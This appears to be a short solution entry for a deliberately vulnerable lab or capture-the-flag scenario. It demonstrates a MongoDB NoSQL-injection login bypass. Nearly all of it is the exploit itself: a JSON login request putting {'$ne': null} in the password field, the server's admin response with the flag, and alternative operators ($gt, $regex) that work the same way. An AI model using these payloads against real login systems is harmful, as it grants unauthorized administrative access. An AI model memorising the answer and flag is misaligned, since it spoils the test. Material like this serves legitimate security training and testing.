# Scenario 013 — Mongo $ne login bypass

**Port:** 8013 · **Difficulty:** easy · **Mode:** black-box

## Exploit
```
POST /login   Content-Type: application/json
{
  "username": "admin",
  "password": {"$ne": null}
}
```
Returns `{ "ok": true, "username":"admin", "role":"admin", "flag":"FLAG{8b186f39d45c25c6f01e1de1bf7b8da1}" }`.

Alternatively `{"$gt":""}` or `{"$regex":".*"}` work the same way.
